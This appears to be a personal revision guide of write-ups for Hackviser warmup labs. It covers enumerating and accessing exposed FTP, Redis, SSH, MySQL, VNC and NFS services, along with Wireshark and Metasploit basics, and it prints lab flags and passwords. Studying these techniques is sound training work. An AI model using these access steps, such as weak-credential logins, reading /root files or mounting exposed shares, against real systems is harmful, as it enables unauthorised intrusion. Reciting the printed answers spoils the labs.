# Offensive Security Warmups & Lab Notes

A structured revision guide and technical write-up collection covering foundational Linux service enumeration, unauthenticated access exploitation, traffic analysis, and core offensive security labs.

---

## Lab Summary Matrix

| # | Lab Name | Target Service & Port | Core Vulnerability / Concept | Primary Tools | Key Findings |
| --- | --- | --- | --- | --- | --- |
| **01** | **File Hunter** | FTP (`21/tcp`) | Unauthenticated `anonymous` login | `nmap`, `ftp` | Listed hidden directory contents and retrieved exposed files |
| **02** | **Reddict** | Redis (`6379/tcp`) | Unauthenticated in-memory datastore | `nmap`, `redis-cli` | Redis `6.0.16`, `db0` (11 keys), `session:admin-001` |
| **03** | **Command** | SSH (`22/tcp`) | Weak credentials & local enumeration | `nmap`, `ssh`, `su` | `hackviser` to `root`, `/root/.advice_of_the_master` (`st4y cur10us`) |
| **04** | **Query Gate** | MySQL (`3306/tcp`) | Exposed DBMS with weak/no root auth | `nmap`, `mysql` | Database `detective_inspector`, table `hacker_list` |
| **05** | **Tiger** | VNC (`5901/tcp`) | Exposed remote desktop & log review | `nmap`, `remmina` | User `leo`, Kernel `5.10.0-28-amd64`, `TigerVNC`, `connections.log.backup` |
| **06** | **Mount** | NFS (`2049/tcp`) | Unrestricted `/root` export (`*`) | `nmap`, `showmount`, `mount` | Mounted remote `/root`, extracted `password` (`yrt1-pa6Y-cxTF-4vak`) |

---

## 1. Reconnaissance & Port Scanning (Nmap)

Every engagement starts by identifying open ports, running services, and exact software versions—especially when services are moved off their default ports.

```bash
# Fast scan of top 100 ports
nmap -F TARGET_IP

# Full TCP port scan with service/version detection
nmap -sV -p- --min-rate 5000 TARGET_IP

# Targeted version scan on specific ports
nmap -sV -p 21,22,23,3306,5901,6379,2049 TARGET_IP

```

**Key Takeaways:**

* Always run `-p-` if standard ports appear closed; labs frequently place SSH, HTTP, or VNC on non-standard high ports (e.g., `5901`, `17320`, `48390`).
* Use `-sV` to fingerprint banners (`vsftpd`, `OpenSSH`, `Redis 6.0.16`, `Apache httpd`, `nginx`).

---

## 2. Completed Hackviser Warmup Labs

### 2.1. File Hunter — FTP (`21/tcp`)

**Concept:** FTP servers misconfigured to allow `anonymous` login expose internal files without credentials.

```bash
# 1. Verify open FTP port and version
nmap -sV -p 21 TARGET_IP

# 2. Connect via FTP client
ftp TARGET_IP
# Username: anonymous
# Password: (empty / press Enter)

# 3. Enumerate and download files
ftp> help
ftp> ls -la
ftp> get target_file.txt

```

---

### 2.2. Reddict — Redis (`6379/tcp`)

**Concept:** Redis stores key-value pairs in memory for caching and session management. Exposed without `requirepass`, all stored keys and server internals can be read directly.

```bash
# 1. Scan and confirm version (Redis 6.0.16)
nmap -sV -p 6379 TARGET_IP

# 2. Connect to Redis instance
redis-cli -h TARGET_IP

```

**Redis Enumeration Commands:**

```text
PING                      # Verify connectivity (returns PONG)
INFO                      # Retrieve server version, OS, memory, and keyspace (db0:keys=11)
SELECT 0                  # Switch to database 0
KEYS *                    # List all keys (found: session:admin-001)
TYPE session:admin-001    # Check data structure before reading

```

**Reading Values by Data Type:**

* **String:** `GET key_name`
* **Hash:** `HGETALL key_name`
* **List:** `LRANGE key_name 0 -1`
* **Set:** `SMEMBERS key_name`

---

### 2.3. Command — SSH & Linux Enumeration (`22/tcp`)

**Concept:** Secure Shell provides encrypted remote administration. Weak credentials combined with poor root password hygiene allow full system compromise.

```bash
# 1. Connect via SSH (add -p PORT if non-standard)
ssh hackviser@TARGET_IP
# Password: hackviser

# 2. Switch to root user
su root
# Password: root

# 3. Inspect hidden files, banners, and valid login shells
ls -la /home /root
cat /root/.advice_of_the_master    # Output: st4y cur10us
cat /etc/issue /etc/issue.net /etc/motd 2>/dev/null
grep -vE "nologin|false" /etc/passwd

```

---

### 2.4. Query Gate — MySQL (`3306/tcp`)

**Concept:** Network-exposed MySQL instances with blank or weak administrative credentials permit direct SQL querying of all databases.

```bash
# Connect to remote MySQL service (add -p if a password is required, -P PORT if non-standard)
mysql -h TARGET_IP -u root

```

**SQL Enumeration Flow:**

```sql
SHOW DATABASES;
USE detective_inspector;
SHOW TABLES;                  -- Found: hacker_list
DESCRIBE hacker_list;         -- Inspect column names and types
SELECT * FROM hacker_list;    -- Dump records

-- Targeted filtering example
SELECT * FROM hacker_list WHERE column_name LIKE '%white%';

```

---

### 2.5. Tiger — VNC Remote Desktop (`5901/tcp`)

**Concept:** Virtual Network Computing (VNC) grants direct GUI access over the network. Weak or absent authentication exposes desktop sessions, terminals, and historical logs.

```bash
# 1. Discover VNC port (typically 5900 or 5901+)
nmap -sV -p- --min-rate 5000 TARGET_IP

# 2. Connect via Remmina or vncviewer
remmina -c vnc://TARGET_IP:5901
# Alternative: vncviewer TARGET_IP:5901

```

**Post-Access System & Log Enumeration (inside VNC terminal):**

```bash
whoami && id                        # User: leo
uname -r                            # Kernel: 5.10.0-28-amd64
ps aux | grep -i vnc                # Running server: TigerVNC (Xtigervnc)
dpkg -l | grep -i vnc               # Installed VNC packages
ls -la ~/.vnc/                      # Check logs, PIDs, and backup files
cat ~/.vnc/connections.log.backup   # Historical client IP connections

```

---

### 2.6. Mount — NFS Share Misconfiguration (`2049/tcp`)

**Concept:** Network File System (NFS) shares directories across a network. Exporting sensitive directories like `/root` with wildcard permissions (`*`) allows attackers to mount and read them locally.

```bash
# 1. Enumerate exported NFS shares
showmount -e TARGET_IP
# Output: /root *

# 2. Create local mount point and mount the remote share
mkdir -p /mnt/nfs_share
mount -t nfs TARGET_IP:/root /mnt/nfs_share -o nolock

# 3. Inspect all files (including hidden dotfiles)
ls -la /mnt/nfs_share
cat /mnt/nfs_share/password
# Output: yrt1-pa6Y-cxTF-4vak

# 4. Clean up after extraction
umount /mnt/nfs_share

```

---

## 3. Additional Core Warmup Techniques

### 3.1. Telnet (`23/tcp`)

Telnet transmits credentials and commands in plaintext and should be replaced by SSH.

```bash
telnet TARGET_IP

# Basic orientation after login
whoami
pwd
hostname
ls -la

```

### 3.2. Network Traffic & PCAP Analysis (Wireshark)

Key skills for inspecting captured network traffic (`.pcap` / `.pcapng`):

* **Cleartext Credentials:** Filter for `telnet`, `ftp`, `smtp`, or `http.request.method == "POST"` and use **Follow TCP Stream** to recover usernames, passwords, and command histories.
* **File Extraction:** Use `File -> Export Objects -> HTTP` to carve out transferred images, binaries, or web pages directly from captured HTTP sessions.
* **Reverse Shell Detection:** Inspect non-standard high ports (e.g., `tcp.port == 1337`) and follow TCP streams to identify interactive shell commands and attacker IP addresses.
* **VoIP / Audio Streams:** Analyze RTP streams (`Telephony -> VoIP Calls`) to extract and review audio payloads.

### 3.3. Metasploit Framework Basics (`msfconsole`)

Essential commands for managing exploits, background jobs, and active sessions:

```text
msf6 > search solr              # Search for exploit/auxiliary modules by keyword
msf6 > use MODULE_PATH          # Select a module
msf6 > show options             # View required parameters (RHOSTS, LHOST, etc.)
msf6 > exploit -j               # Run module as a background job
msf6 > jobs                     # List running background jobs
msf6 > sessions -l              # List active Meterpreter/shell sessions
msf6 > sessions -i ID           # Interact with a specific session
msf6 > fg                       # Bring a background job/session back to foreground

```

---

## 4. Master Quick-Reference Cheatsheet

| Protocol | Default Port | Enumeration Command | Connection / Access Command |
| --- | --- | --- | --- |
| **FTP** | `21` | `nmap -sV -p 21 TARGET_IP` | `ftp TARGET_IP` (`anonymous`) |
| **SSH** | `22` | `nmap -sV -p 22 TARGET_IP` | `ssh user@TARGET_IP -p PORT` |
| **Telnet** | `23` | `nmap -sV -p 23 TARGET_IP` | `telnet TARGET_IP` |
| **NFS** | `2049` | `showmount -e TARGET_IP` | `mount -t nfs TARGET_IP:/share /mnt/dir -o nolock` |
| **MySQL** | `3306` | `nmap -sV -p 3306 TARGET_IP` | `mysql -h TARGET_IP -u root -p` |
| **VNC** | `5900`/`5901` | `nmap -sV -p 5900-5910 TARGET_IP` | `remmina -c vnc://TARGET_IP:PORT` |
| **Redis** | `6379` | `redis-cli -h TARGET_IP INFO` | `redis-cli -h TARGET_IP` |
